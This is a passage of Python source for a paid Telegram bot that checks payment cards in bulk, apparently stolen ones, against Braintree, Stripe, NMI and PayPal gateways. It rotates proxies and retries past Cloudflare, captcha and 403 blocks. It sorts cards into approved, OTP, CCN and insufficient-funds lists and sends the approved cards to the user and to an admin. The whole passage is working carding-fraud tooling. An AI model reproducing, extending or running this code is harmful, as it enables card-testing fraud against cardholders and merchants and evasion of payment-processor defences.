            result_type_from_gateway = mejor_result_dict.get('result_type', '')
            self.current_result = gateway_message or gateway_status

            # فلتر VBV — PASSED فقط أو OTP فقط
            if self.vbv_filter and gateway_status == 'approved':
                if self.vbv_filter == 'PASSED' and result_type_from_gateway != "CHARGE":
                    gateway_status = 'declined'
                    gateway_message = "Filtered (only PASSED)"
                elif self.vbv_filter == 'OTP' and result_type_from_gateway != "OTP":
                    gateway_status = 'declined'
                    gateway_message = "Filtered (only OTP)"

            if gateway_status == 'approved':
                self.approved_cards.append(cc)
                if result_type_from_gateway == "CHARGE":
                    msg_result = "#PASSED ✅"
                    status_emoji = "𝐏𝐀𝐒𝐒𝐄𝐃 ✅"
                    self.stats['cvv'] += 1
                    is_important_result = True
                elif result_type_from_gateway == "OTP":
                    msg_result = "#OTP"
                    status_emoji = "🔐 OTP REQUIRED"
                    self.stats['cvv'] += 1
                    is_important_result = True
                elif result_type_from_gateway == "CCN":
                    msg_result = "#CCN ✅"
                    status_emoji = "𝐂𝐂𝐍 ✅"
                    self.stats['cvv'] += 1
                    is_important_result = True
                elif result_type_from_gateway == "INSUFFICIENT_FUNDS":
                    msg_result = "#INSUFFICIENT_FUNDS ✅"
                    status_emoji = "𝐈𝐍𝐒𝐔𝐅𝐅𝐈𝐂𝐈𝐄𝐍𝐓 𝐅𝐔𝐍𝐃𝐒 ✅"
                    self.stats['cvv'] += 1
                    is_important_result = True
                elif result_type_from_gateway == "EXPIRED":
                    msg_result = "#EXPIRED ✅"
                    status_emoji = "𝐄𝐗𝐏𝐈𝐑𝐄𝐃 ✅"
                    self.stats['cvv'] += 1
                    is_important_result = True
                else:
                    msg_result = f"#𝐀𝐏𝐏𝐑𝐎𝐕𝐄𝐃 ✅ - {gateway_message}"
                    status_emoji = "𝐀𝐏𝐏𝐑𝐎𝐕𝐄𝐃  ✅"
                    self.stats['cvv'] += 1
                    is_important_result = True
            else:
                # ✨ هل ده خطأ شبكة/بروكسي؟
                is_network_error = False
                if gateway_status == 'error' or result_type_from_gateway == 'ERROR':
                    err_lower = str(gateway_message).lower()
                    net_keywords = [
                        'httpsconnectionpool', 'max retries exceeded', 'connection refused',
                        'connection reset', 'timed out', 'timeout', 'proxy',
                        'failed to establish a new connection', 'name or service not known',
                        'tunnel connection failed', 'ssl error', 'certificate verify failed',
                        'temporary failure in name resolution', 'connection aborted',
                        'no route to host', 'unreachable', 'curl: ('
                    ]
                    if any(k in err_lower for k in net_keywords) or 'HTTPSConnectionPool' in str(gateway_message):
                        is_network_error = True
                        if proxy_to_use:
                            try:
                                from gates.shopify.shopi import remove_dead_proxy
                                remove_dead_proxy(proxy_to_use)
                                logging.info(f"[BraintreeChecker] Removed dead proxy: {proxy_to_use[:30]}...")
                            except Exception as e_rm:
                                logging.error(f"[BraintreeChecker] proxy cleanup failed: {e_rm}")

                if is_network_error:
                    msg_result = f"#PROXY_ERROR 🔄 - {str(gateway_message)[:50]}..."
                    status_emoji = "🔄 PROXY ERROR"
                    self.current_result = "PROXY ERROR"
                    is_important_result = True   # عشان تتبعت لو الفحص جماعي
                else:
                    msg_result = f"#𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃 ❌ - {gateway_message}"
                    status_emoji = "𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃  ❌"
                    is_important_result = False
                
                self.stats['declined'] += 1
            send_to_user = False
            if self.is_single_card:
                send_to_user = True
            elif is_important_result:
                send_to_user = True
            if send_to_user:
                user_username = self.message_context.from_user.username
                user_display = f"@{user_username}" if user_username else f"User ID: {self.user_id}"
                gw_labels = {
                    'braintree':      'Braintree Auth 🔥',
                    'braintree_vbv':  'Braintree VBV 3DS2 🔐',
                    'authnet':        'NMI $10 💸',
                    'braintree_1usd': 'Braintree $1 Charge 💸',
                    'stripe_2usd':    'Angels Envy 💸',
                    'bt_612':         'Braintree PayPal 🅿️',
                    'paypal_7usd':    'PayPal $7 Charge 💸',
                }
                gw_label = gw_labels.get(self.gateway_key, 'Braintree Auth 🔥')

                sections = [
                    ("💳 CARD", cc),
                    ("✨ STATUS", status_emoji),
                    ("📝 RESULT", msg_result),
                    ("⚙️ GATEWAY", gw_label),
                    ("🌐 PROXY", f"{formatted_ip} [LIVE]"),
                    ("SEPARATOR", ""),
                    ("📊 BIN", bin_format),
                    ("🌍 COUNTRY", f"{country} - {emoji}"),
                    ("🏦 BANK", bank),
                    ("SEPARATOR", ""),
                    ("🤵 BY", user_display)
                ]
                msg_content = format_bot_message("💳 CARD CHECK RESULT", sections)
                try:
                    self.bot_instance.send_message(self.user_id, msg_content, parse_mode='HTML')
                    logging.info(f"Sent result to user {self.user_id}: {msg_result}")
                except Exception as e_send:
                    logging.warning(f"Failed to send result message to {self.user_id}: {e_send}")
                    try:
                        import re
                        clean_msg = re.sub(r'<tg-emoji[^>]*>|<\/tg-emoji>', '', msg_content)
                        self.bot_instance.send_message(self.user_id, clean_msg, parse_mode='HTML')
                    except: pass
            if gateway_status == 'approved' and not self.skip_admin_alert:
                send_to_admin(cc, gateway_message, bank, scheme, card_type, country, emoji, "Braintree [Paid]", self.user_id, self.message_context.from_user.username or "N/A", level)
            if not self.is_single_card:
                self.update_processing_message(cc)
            delay_time = random.randint(0, 1)
            self._stop_event.wait(delay_time)
        except Exception as e:
            logging.error(f"Error processing card {cc} for user {self.user_id}: {e}")
            try:
                self.bot_instance.send_message(self.user_id, f"An error occurred processing card {cc}. Skipping.")
            except Exception as e_send:
                 logging.error(f"Failed to notify user {self.user_id} about card processing error: {e_send}")
        return not self.is_stopped()
    def run(self, cards_list):
        try:
            self.stats['total'] = len(cards_list)
            self.is_single_card = (self.stats['total'] == 1)
            self.is_first_card = True
            if self.stats['total'] == 0:
                try:
                    self.bot_instance.send_message(self.user_id, "No valid cards found to process.")
                except Exception as e_send: 
                    logging.warning(f"Failed to send 'no valid cards' message to {self.user_id}: {e_send}")
                self.stop()
                return
            max_cards = 10000
            if self.stats['total'] > max_cards:
                try:
                    if hasattr(self.message_context, 'reply_to'):
                        self.message_context.reply_to(f"⚠️ You provided {len(cards_list)} cards. Only the first {max_cards} will be processed.")
                    else:
                        self.bot_instance.send_message(self.user_id, f"⚠️ You provided {len(cards_list)} cards. Only the first {max_cards} will be processed.")
                except Exception as e_send: 
                    logging.warning(f"Failed to send 'too many cards' message to {self.user_id}: {e_send}")
                cards_list = cards_list[:max_cards]
                self.stats['total'] = len(cards_list)
                self.is_single_card = (self.stats['total'] == 1)
            if not self.is_single_card:
                self.update_status()
                self.update_processing_message("Starting...")
            for cc in cards_list:
                if self.is_stopped():
                    try:
                        self.bot_instance.send_message(self.user_id, "Scan stopped.")
                    except Exception as e_send: 
                        logging.warning(f"Failed to send 'scan stopped' message to {self.user_id}: {e_send}")
                    break
                if not self.process_card(cc):
                    break
            send_approved_summary_file(
                self.bot_instance, self.user_id, self.gateway_label,
                self.approved_cards, force=False
            )
            if not self.is_stopped():
                try:
                    self.bot_instance.send_message(self.user_id, "<b>Scanning complete! All cards have been processed.</b>")
                except Exception as e_send:
                    logging.warning(f"Failed to send scan complete message to {self.user_id}: {e_send}")
        except Exception as e:
            logging.error(f"Error in CardChecker.run for user {self.user_id}: {e}")
            try:
                self.bot_instance.send_message(self.user_id, "❌ An error occurred while processing your request.")
            except Exception as e_send:
                 logging.error(f"Failed to notify user {self.user_id} about run error: {e_send}")
        finally:
            unregister_checker(self.user_id, self)

class StripeChecker:
    def __init__(self, bot_instance, user_id, message_context, gateway_func=None, gateway_key='stripe_auth'):
        self.bot_instance = bot_instance
        self.user_id = user_id
        self.message_context = message_context
        self._stop_event = threading.Event()
        self.stats_lock = threading.Lock()
        self.msg_lock = threading.Lock()
        self.stats = {'cvv': 0, 'declined': 0, 'total': 0, 'processed': 0}
        # ✨ قائمة البطاقات اللي فشلت بسبب مشكلة شبكة
        self.error_cards = []
        self.error_cards_lock = threading.Lock()

        # ✨ قوائم تجميع للـ OTP و Approved
        self.otp_cards = []
        self.approved_cards = []
        self.is_retry_pass = False  # عشان نعرف إننا في مرحلة إعادة الفحص
        self.status_message_id = None
        self.processing_message_id = None
        self.thread = None
        self.end_time = None
        self.is_single_card = False
        self.is_first_card = True
        self.current_result = "Starting..."
        self.gateway_func = gateway_func
        self.gateway_key = gateway_key
        self.proxies = get_gateway_proxies(user_id, gateway_key)
    def stop(self):
        self._stop_event.set()
        self.end_time = time.time()
    def is_stopped(self):
        return self._stop_event.is_set()
    def update_status(self):
        pass
    def update_processing_message(self, cc):
        with self.msg_lock:
            # ✨ منع السبام وتليجرام 429
            now = time.time()
            if not hasattr(self, '_last_ui_update'):
                self._last_ui_update = 0
            if now - self._last_ui_update < 3.0:
                return
            self._last_ui_update = now
            
            mes = types.InlineKeyboardMarkup(row_width=1)
            cm1 = types.InlineKeyboardButton(f"• {cc} | {self.current_result[:30]} •", callback_data='_u8_ignore', style="primary")
            cm2 = types.InlineKeyboardButton(f"𝐀𝐏𝐏𝐑𝐎𝐕𝐄𝐃 : [ {self.stats['cvv']} ]", callback_data='_x_ignore_cvv', style="success", icon_custom_emoji_id="5888604607554262373")
            cm3 = types.InlineKeyboardButton(f"𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃 : [ {self.stats['declined']} ]", callback_data='_x_ignore_dead', style="danger", icon_custom_emoji_id="5042112436648281096")
            cm4 = types.InlineKeyboardButton(f"Remaining: [ {self.stats['total'] - self.stats['processed']} ]", callback_data='_x_ignore_rem', style="primary", icon_custom_emoji_id="5382194935057372936")
            cm5 = types.InlineKeyboardButton("Stop", callback_data=f'stop_{self.user_id}', style="danger", icon_custom_emoji_id="6084515769780013003")
            mes.add(cm1, cm2, cm3, cm4, cm5)
            text_content = premium_emoji("⏳ <b>Wait for processing...</b>\n\n👑 <b>By:</b> @WTF_Ughh\n⚙️ <b>Gateway:</b> Stripe Auth ⚡")
            try:
                if not self.processing_message_id:
                    msg = self.bot_instance.send_message(self.user_id, text_content, reply_markup=mes, parse_mode='HTML')
                    self.processing_message_id = msg.message_id
                else:
                    self.bot_instance.edit_message_text(chat_id=self.user_id, message_id=self.processing_message_id, text=text_content, reply_markup=mes, parse_mode='HTML')
            except Exception as e:
                logging.warning(f"Failed to update processing message for user {self.user_id}: {e}")
                self.processing_message_id = None
    def process_card(self, cc):
        if self.is_stopped(): return
        expiry_time = get_subscription(self.user_id)
        if not expiry_time:
            try:
                self.bot_instance.send_message(self.user_id, "Your subscription has ended. Stopping scan.")
            except Exception as e_send:
                logging.warning(f"Failed to send subscription message to {self.user_id}: {e_send}")
            self.stop()
            return False
        try:
            if self.is_first_card:
                logging.info(f"First card for user {self.user_id}, adding extra delay...")
                time.sleep(random.uniform(0, 1))
                self.is_first_card = False
            expiry_dt = datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S.%f') if '.' in expiry_time else datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S')
            if datetime.now() >= expiry_dt:
                try:
                    self.bot_instance.send_message(self.user_id, "Your subscription expired during the scan. Stopping.")
                except Exception as e_send:
                     logging.warning(f"Failed to send subscription expired during scan message to {self.user_id}: {e_send}")
                remove_subscription(self.user_id)
                self.stop()
                return False
            if self.gateway_func:
                gateway = self.gateway_func
            else:
                gateway = random.choice([mejorstripe, mejorstripe2, mejorstripe3, mejorstripe4, mejorstripe5, mejorstripe6])
            proxy_to_use = random.choice(self.proxies) if self.proxies else ""
            print(f"Using gateway: {gateway.__name__} | Proxy: {'yes' if proxy_to_use else 'no'}")

            # ✨ محاولة حتى 3 مرات — بعضها بيفشل بسبب البروكسي
            mejor_result_dict = None
            last_error = ""
            for _attempt in range(3):
                if self.is_stopped():
                    return False
                try:
                    try:
                        mejor_result_dict = gateway(cc, proxy_str=proxy_to_use)
                    except TypeError:
                        mejor_result_dict = gateway(cc)

                    # ✨ لو رجّع ERROR كـ dict (مش Exception) → اعتبره فشل مؤقت
                    if (isinstance(mejor_result_dict, dict)
                            and mejor_result_dict.get('result_type') == 'ERROR'):
                        err_str = str(mejor_result_dict.get('message', '')).lower()
                        last_error = mejor_result_dict.get('message', 'gateway error')
                        retry_keys = [
                            'unreachable', '403', 'forbidden', 'blocked',
                            'cloudflare', 'captcha', 'nonce', 'pk_live',
                            'site unreachable', 'timeout', 'connection',
                        ]
                        if any(k in err_str for k in retry_keys):
                            proxy_to_use = random.choice(self.proxies) if self.proxies else None
                            print(f"  [RETRY-DICT] {last_error[:60]}")
                            time.sleep(1)
                            continue
                    break  # نجحت
                except Exception as _e:
                    err_str = str(_e).lower()
                    last_error = str(_e)[:120]
                    # لو خطأ اتصال/موقع، جرب بروكسي تاني
                    retry_keys = [
                        'remote', 'disconnect', 'timeout', 'connection', 'reset',
                        'aborted', 'unreachable', '403', 'forbidden', 'blocked',
                        'site unreachable', 'cloudflare', 'captcha',
                    ]
                    if any(k in err_str for k in retry_keys):
                        proxy_to_use = random.choice(self.proxies) if self.proxies else None
                        print(f"  retry with another proxy... ({last_error[:60]})")
                        time.sleep(1)
                        continue
                    # خطأ تاني، اطلع بره
                    break

            if mejor_result_dict is None:
                # ✨ خزّن البطاقة عشان نعيد فحصها
                if not self.is_retry_pass:
                    with self.error_cards_lock:
                        self.error_cards.append(cc)
                    print(f"  [SAVED] {cc} for retry ({last_error[:50]})")
                
                mejor_result_dict = {
                    "status": "error",
                    "message": f"Connection failed: {last_error[:80]}",
                    "result_type": "ERROR",
                    "card_info": {},
                }

            # ✨ حماية: لو رجع string بدل dict
            if isinstance(mejor_result_dict, str):
                try:
                    parsed = json.loads(mejor_result_dict)
                except Exception:
                    parsed = None

                if isinstance(parsed, dict):
                    err_obj = parsed.get('error', {})
                    if isinstance(err_obj, dict):
                        err_msg = err_obj.get('message', 'Declined')
                    else:
                        err_msg = str(err_obj)
                    mejor_result_dict = {
                        "status": "declined",
                        "message": err_msg,
                        "result_type": "DECLINED",
                        "card_info": {},
                    }
                else:
                    mejor_result_dict = {
                        "status": "error",
                        "message": str(mejor_result_dict)[:200],
                        "result_type": "ERROR",
                        "card_info": {},
                    }
            errors_logger.info(f"User {self.user_id} paid check for {cc}... Raw Stripe result: {json.dumps(mejor_result_dict, ensure_ascii=False)}")
            gateway_card_info = mejor_result_dict.get('card_info', {})
            bank = gateway_card_info.get('bank_name', "Unknown Bank")
            scheme = gateway_card_info.get('scheme', "Unknown")
            card_type = gateway_card_info.get('type', "Unknown")
            country = gateway_card_info.get('country_full_name', "Unknown Country")
            emoji = gateway_card_info.get('country_flag', "🌍")
            level = gateway_card_info.get('level', "Unknown")
            level = gateway_card_info.get('level') or "Unknown"
            if level and level not in ("Unknown", "unknown"):
                bin_format = f"{cc[:6]} - {scheme} - {level} - {card_type}"
            else:
                bin_format = f"{cc[:6]} - {scheme} - {card_type}"
            proxy_ip = mejor_result_dict.get('proxy_ip', 'Device IP')
            formatted_ip = format_ip_display(proxy_ip)
            if bank == "Unknown Bank" or scheme == "Unknown" or card_type == "Unknown":
                bin_info_fallback = get_bin_info(cc[:6])
                bank = bin_info_fallback['bank'] if bank == "Unknown Bank" else bank
                scheme = bin_info_fallback['scheme'] if scheme == "Unknown" else scheme
                card_type = bin_info_fallback['type'] if card_type == "Unknown" else card_type
                country = bin_info_fallback['country'] if country == "Unknown Country" else country
                emoji = bin_info_fallback['emoji'] if emoji == "🌍" else emoji
            self.stats['processed'] += 1
            self.update_status()
            gateway_status = mejor_result_dict.get('status', 'declined')
            gateway_message = mejor_result_dict.get('message', '')
            self.current_result = gateway_message or gateway_status
            skip_send = False
            result_type_from_gateway = mejor_result_dict.get('result_type', '')

            # ⚠️ حماية: لو بوابة رجّعت ERROR صريح (مش نتيجة كارت)
            if gateway_status == 'error' or result_type_from_gateway == 'ERROR':
                if not self.is_retry_pass:
                    with self.error_cards_lock:
                        self.error_cards.append(cc)
                print(f"  [ERROR-SAVED] {cc} -> {str(gateway_message)[:80]}")
                if not self.is_single_card:
                    self.update_processing_message(cc)
                return not self.is_stopped()
            if gateway_status in ['approved', 'succeeded']:
                self.approved_cards.append(cc)
                # ✨ لو result_type = OTP → اتحسب كـ OTP
                if result_type_from_gateway == "OTP":
                    msg_result = "#OTP"
                    status_emoji = "🔐 OTP REQUIRED"
                    self.stats['cvv'] += 1
                    is_important_result = True
                    self.otp_cards.append(cc)
                    skip_send = not self.is_single_card
                else:
                    msg_result = "#Approved"
                    status_emoji = "𝐀𝐏𝐏𝐑𝐎𝐕𝐄𝐃  ✅"
                    self.stats['cvv'] += 1
                    is_important_result = True
            elif gateway_status == 'requires_action':
                msg_result = "#OTP"
                status_emoji = " ✅OTP✅"
                self.stats['cvv'] += 1
                is_important_result = True
                self.otp_cards.append(cc)        # ✨ تجميع في ملف منفصل
                # ✨ يتبعت فورًا في حالة اليدوي، ويتخزن لو فحص جماعي
                skip_send = not self.is_single_card
            elif gateway_status == 'Your card number is incorrect':
                msg_result = "#Your_card_number_is_incorrect"
                status_emoji = " ❌𝐘𝐎𝐔𝐑 𝐂𝐀𝐑𝐃 𝐍𝐔𝐌𝐁𝐄𝐑 𝐈𝐒 𝐈𝐍𝐂𝐎𝐑𝐑𝐄𝐂𝐓❌"
                self.stats['declined'] += 1
                is_important_result = True
            else:
                msg_result = "#Declined"
                status_emoji = "𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃  ❌"
                self.stats['declined'] += 1
                is_important_result = False
                if gateway_message and self.is_single_card:
                    decline_reason = mejor_result_dict.get('message', 'Declined')
                    if len(decline_reason) > 50:
                        decline_reason = decline_reason[:50] + "..."
                    msg_result = f"#𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃 - {decline_reason}"
            send_to_user = False
            if self.is_single_card:
                send_to_user = True
            elif is_important_result:
                send_to_user = True

            # ✨ OTP مايتبعتش دلوقتي — هيتحط في ملف
            if skip_send:
                send_to_user = False

            if send_to_user:
                user_username = self.message_context.from_user.username
                user_display = f"@{user_username}" if user_username else f"User ID: {self.user_id}"
                gate_name = f"[{gateway.__name__}]"
                sections = [
                    ("💳 CARD", cc),
                    ("✨ STATUS", status_emoji),
                    ("📝 RESULT", msg_result),
                    ("⚙️ GATEWAY", f"Stripe Auth {gate_name}"),
                    ("🌐 PROXY", f"{formatted_ip} [LIVE]"),
                    ("SEPARATOR", ""),
                    ("📊 BIN", bin_format),
                    ("🌍 COUNTRY", f"{country} - {emoji}"),
                    ("🏦 BANK", bank),
                    ("SEPARATOR", ""),
                    ("🤵 BY", user_display)
                ]
                msg_content = format_bot_message("💳 CARD CHECK RESULT", sections)
                try:
                    self.bot_instance.send_message(self.user_id, msg_content, parse_mode='HTML')
                    logging.info(f"Sent result to user {self.user_id}: {msg_result}")
                except Exception as e_send:
                    logging.warning(f"Failed to send result message to {self.user_id}: {e_send}")
                    try:
                        import re
                        clean_msg = re.sub(r'<tg-emoji[^>]*>|<\/tg-emoji>', '', msg_content)
                        self.bot_instance.send_message(self.user_id, clean_msg, parse_mode='HTML')
                    except: pass
            if gateway_status == 'approved':
                send_to_admin(cc, "APPROVED", bank, scheme, card_type, country, emoji, "Stripe [Paid]", self.user_id, self.message_context.from_user.username or "N/A", level)
            if not self.is_single_card:
                self.update_processing_message(cc)
            delay_time = random.randint(0, 1)
            self._stop_event.wait(delay_time)
        except Exception as e:
            logging.error(f"Error processing card {cc} for user {self.user_id}: {e}")
            try:
                self.bot_instance.send_message(self.user_id, f"An error occurred processing card {cc}. Skipping.")
            except Exception as e_send:
                 logging.error(f"Failed to notify user {self.user_id} about card processing error: {e_send}")
        return not self.is_stopped()
    def _send_summary_files(self):
        """يرسل ملفين: OTP + Approved في نهاية الفحص (للفحص الجماعي فقط)."""
        if self.is_single_card and self.user_id != admin_id:
            return

        ts = int(time.time())

        # ─── ملف OTP ───
        if self.otp_cards:
            try:
                fname = f"otp_stripe_{self.user_id}_{ts}.txt"
                with open(fname, 'w', encoding='utf-8') as f:
                    f.write("━" * 40 + "\n")
                    f.write("        🔐  OTP CARDS\n")
                    f.write("━" * 40 + "\n\n")
                    for i, c in enumerate(self.otp_cards, 1):
                        f.write(f"  {i:>3}. {c}\n")
                    f.write("\n" + "━" * 40 + "\n")
                    f.write(f"  ⚙️  Gateway : Stripe Auth\n")
                    f.write(f"  📊  Total   : {len(self.otp_cards)}\n")
                    f.write(f"  ⏱️  Time    : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                    f.write("━" * 40 + "\n")

                with open(fname, 'rb') as f:
                    self.bot_instance.send_document(
                        self.user_id, f,
                        caption=premium_emoji(
                            f"🔐 <b>OTP Cards — Stripe Auth</b>\n\n"
                            f"📊 <b>{len(self.otp_cards)}</b> card(s) saved"
                        ),
                        parse_mode='HTML'
                    )
                os.remove(fname)
            except Exception as e:
                logging.error(f"[StripeChecker] OTP file send failed: {e}")

        # ─── ملف Approved ───
        if self.approved_cards:
            try:
                fname = f"approved_stripe_{self.user_id}_{ts}.txt"
                with open(fname, 'w', encoding='utf-8') as f:
                    f.write("━" * 40 + "\n")
                    f.write("        ✅  APPROVED CARDS\n")
                    f.write("━" * 40 + "\n\n")
                    for i, c in enumerate(self.approved_cards, 1):
                        f.write(f"  {i:>3}. {c}\n")
                    f.write("\n" + "━" * 40 + "\n")
                    f.write(f"  ⚙️  Gateway : Stripe Auth\n")
                    f.write(f"  📊  Total   : {len(self.approved_cards)}\n")
                    f.write(f"  ⏱️  Time    : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                    f.write("━" * 40 + "\n")

                with open(fname, 'rb') as f:
                    self.bot_instance.send_document(
                        self.user_id, f,
                        caption=premium_emoji(
                            f"✅ <b>Approved Cards — Stripe Auth</b>\n\n"
                            f"📊 <b>{len(self.approved_cards)}</b> card(s) saved"
                        ),
                        parse_mode='HTML'
                    )
                os.remove(fname)
            except Exception as e:
                logging.error(f"[StripeChecker] Approved file send failed: {e}")


    def run(self, cards_list):
        try:
            self.stats['total'] = len(cards_list)
            self.is_single_card = (self.stats['total'] == 1)
            self.is_first_card = True
            if self.stats['total'] == 0:
                try:
                    self.bot_instance.send_message(self.user_id, "No valid cards found to process.")
                except Exception as e_send: 
                    logging.warning(f"Failed to send 'no valid cards' message to {self.user_id}: {e_send}")
                self.stop()
                return
            max_cards = 100000
            if self.stats['total'] > max_cards:
                try:
                    if hasattr(self.message_context, 'reply_to'):
                        self.message_context.reply_to(f"⚠️ You provided {len(cards_list)} cards. Only the first {max_cards} will be processed.")
                    else:
                        self.bot_instance.send_message(self.user_id, f"⚠️ You provided {len(cards_list)} cards. Only the first {max_cards} will be processed.")
                except Exception as e_send: 
                    logging.warning(f"Failed to send 'too many cards' message to {self.user_id}: {e_send}")
                cards_list = cards_list[:max_cards]
                self.stats['total'] = len(cards_list)
                self.is_single_card = (self.stats['total'] == 1)
            if not self.is_single_card:
                self.update_status()
                self.update_processing_message("Starting...")
            if self.is_single_card:
                self.process_card(cards_list[0])
            else:
                import concurrent.futures
                from concurrent.futures import ThreadPoolExecutor
                executor = ThreadPoolExecutor(max_workers=10)
                try:
                    futures = []
                    for cc in cards_list:
                        if self.is_stopped(): break
                        futures.append(executor.submit(self.process_card, cc))
                    for future in concurrent.futures.as_completed(futures):
                        if self.is_stopped():
                            break
                        try:
                            future.result()
                        except:
                            pass
                finally:
                    executor.shutdown(wait=False, cancel_futures=True)
            # ═══════════════════════════════════════════════════
            # ✨ إعادة فحص البطاقات اللي فشلت بسبب مشاكل الاتصال
            # ═══════════════════════════════════════════════════
            max_retry_rounds = 2  # جرب مرتين
            for retry_round in range(max_retry_rounds):
                if self.is_stopped():
                    break
                
                with self.error_cards_lock:
                    cards_to_retry = list(self.error_cards)
                    self.error_cards.clear()
                
                if not cards_to_retry:
                    break
                
                try:
                    self.bot_instance.send_message(
                        self.user_id,
                        premium_emoji(
                            f"🔄 <b>إعادة فحص {len(cards_to_retry)} بطاقة</b>\n"
                            f"<i>(جولة إعادة {retry_round + 1}/{max_retry_rounds})</i>"
                        ),
                        parse_mode='HTML'
                    )
                except Exception:
                    pass
                
                self.is_retry_pass = True
                self.stats['total'] += len(cards_to_retry)
                
                for cc in cards_to_retry:
                    if self.is_stopped():
                        break
                    try:
                        self.process_card(cc)
                    except Exception as e:
                        logging.error(f"Retry error for {cc}: {e}")
                    time.sleep(random.uniform(1, 2))
                
                self.is_retry_pass = False
            
            # ✨ بلاغ نهائي عن البطاقات اللي لسه فاشلة
            with self.error_cards_lock:
                still_failed = list(self.error_cards)
            
            if still_failed:
                try:
                    self.bot_instance.send_message(
                        self.user_id,
                        premium_emoji(
                            f"⚠️ <b>{len(still_failed)} بطاقة فشلت بعد كل المحاولات</b>\n"
                            f"<i>مشاكل شبكة/بروكسي — جرب تفحصها تاني لاحقاً</i>"
                        ),
                        parse_mode='HTML'
                    )
                except Exception:
                    pass
            
            # ═══════════════════════════════════════════════════
            # ✨ إرسال الملفات (OTP + Approved) في النهاية
            # ═══════════════════════════════════════════════════
            self._send_summary_files()

            if not self.is_stopped():
                try:
                    self.bot_instance.send_message(self.user_id, "<b>Scanning complete! All cards have been processed.</b>")
                except Exception as e_send:
                    logging.warning(f"Failed to send scan complete message to {self.user_id}: {e_send}")
        except Exception as e:
            logging.error(f"Error in CardChecker.run for user {self.user_id}: {e}")
            try:
                self.bot_instance.send_message(self.user_id, "❌ An error occurred while processing your request.")
            except Exception as e_send:
                 logging.error(f"Failed to notify user {self.user_id} about run error: {e_send}")
        finally:
            global active_checkers
            unregister_checker(self.user_id, self)
class StripeCharge:
    def __init__(self, bot_instance, user_id, message_context):
        self.bot_instance = bot_instance
        self.user_id = user_id
        self.message_context = message_context
        self._stop_event = threading.Event()
        self.stats = {
            "charge": 0,
            "insufficient": 0,
            "ccn": 0,
            "expired": 0,
            "cvv": 0,
            "declined": 0,
            "incorrect_cvc": 0,
            "total": 0,
            "processed": 0,
        }
        self.status_message_id = None
        self.processing_message_id = None
        self.thread = None
        self.end_time = None
        self.is_single_card = False
        self.is_first_card = True
        self.current_result = "Starting..."
        # ← بروكسيات المستخدم
        self.proxies = get_gateway_proxies(user_id, 'stripe_charge')
        self.gateway_key = 'stripe_charge'
        self.approved_cards = []
        self.otp_cards = []
    def stop(self):
        self._stop_event.set()
        self.end_time = time.time()
    def is_stopped(self):
        return self._stop_event.is_set()
    def update_status(self):
        pass
    def update_processing_message(self, cc):
        mes = types.InlineKeyboardMarkup(row_width=1)
        cm1 = types.InlineKeyboardButton(f"• {cc} | {self.current_result[:30]} •", callback_data='_u8_ignore', style="primary")
        cm2 = types.InlineKeyboardButton(f"𝐂𝐇𝐀𝐑𝐆𝐄𝐃 : [ {self.stats['charge']} ]", callback_data='_x_ignore_charge', style="success", icon_custom_emoji_id="5472030678633684592")
        cm3 = types.InlineKeyboardButton(f"𝐈𝐍𝐒𝐔𝐅𝐅𝐈𝐂𝐈𝐄𝐍𝐓 : [ {self.stats['insufficient']} ]", callback_data='_x_ignore_insuf', style="success", icon_custom_emoji_id="5888604607554262373")
        cm4 = types.InlineKeyboardButton(f"CCN : [ {self.stats['ccn']} ]", callback_data='_x_ignore_ccn', style="success", icon_custom_emoji_id="5472250091332993630")
        cm5 = types.InlineKeyboardButton(f"𝐄𝐗𝐏𝐈𝐑𝐄𝐃 : [ {self.stats['expired']} ]", callback_data='_x_ignore_exp', style="danger", icon_custom_emoji_id="5042112436648281096")
        cm6 = types.InlineKeyboardButton(f"CVV : [ {self.stats['cvv']} ]", callback_data='_x_ignore_cvv', style="success", icon_custom_emoji_id="5888604607554262373")
        cm7 = types.InlineKeyboardButton(f"𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃 : [ {self.stats['declined']} ]", callback_data='_x_ignore_dead', style="danger", icon_custom_emoji_id="5042112436648281096")
        cm8 = types.InlineKeyboardButton(f"Remaining: [ {self.stats['total'] - self.stats['processed']} ]", callback_data='_x_ignore_rem', style="primary", icon_custom_emoji_id="5382194935057372936")
        cm9 = types.InlineKeyboardButton("Stop", callback_data=f'stop_{self.user_id}', style="danger", icon_custom_emoji_id="6084515769780013003")
        mes.add(cm1, cm2, cm3, cm4, cm5, cm6, cm7, cm8, cm9)
        text_content = premium_emoji("⏳ <b>Wait for processing...</b>\n\n👑 <b>By:</b> @WTF_Ughh\n⚙️ <b>Gateway:</b> Stripe Charge 🔥")
        try:
            if not self.processing_message_id:
                msg = self.bot_instance.send_message(self.user_id, text_content, reply_markup=mes, parse_mode='HTML')
                self.processing_message_id = msg.message_id
            else:
                self.bot_instance.edit_message_text(chat_id=self.user_id, message_id=self.processing_message_id, text=text_content, reply_markup=mes)
        except Exception as e:
            logging.warning(f"Failed to update processing message for user {self.user_id}: {e}")
            self.processing_message_id = None
    def process_card(self, cc):
        if self.is_stopped(): return
        expiry_time = get_subscription(self.user_id)
        if not expiry_time:
            try:
                self.bot_instance.send_message(self.user_id, "Your subscription has ended. Stopping scan.")
            except Exception as e_send:
                logging.warning(f"Failed to send subscription message to {self.user_id}: {e_send}")
            self.stop()
            return False
        try:
            if self.is_first_card:
                logging.info(f"First card for user {self.user_id}, adding extra delay...")
                time.sleep(random.uniform(0, 1))
                self.is_first_card = False
            expiry_dt = datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S.%f') if '.' in expiry_time else datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S')
            if datetime.now() >= expiry_dt:
                try:
                    self.bot_instance.send_message(self.user_id, "Your subscription expired during the scan. Stopping.")
                except Exception as e_send:
                     logging.warning(f"Failed to send subscription expired during scan message to {self.user_id}: {e_send}")
                remove_subscription(self.user_id)
                self.stop()
                return False
            charge_result_dict = {'status': 'error', 'message': 'Connection Failed'}
            try:
                proxy = random.choice(self.proxies) if self.proxies else ""
                charge_result_dict = montanadon(cc, proxy_str=proxy)
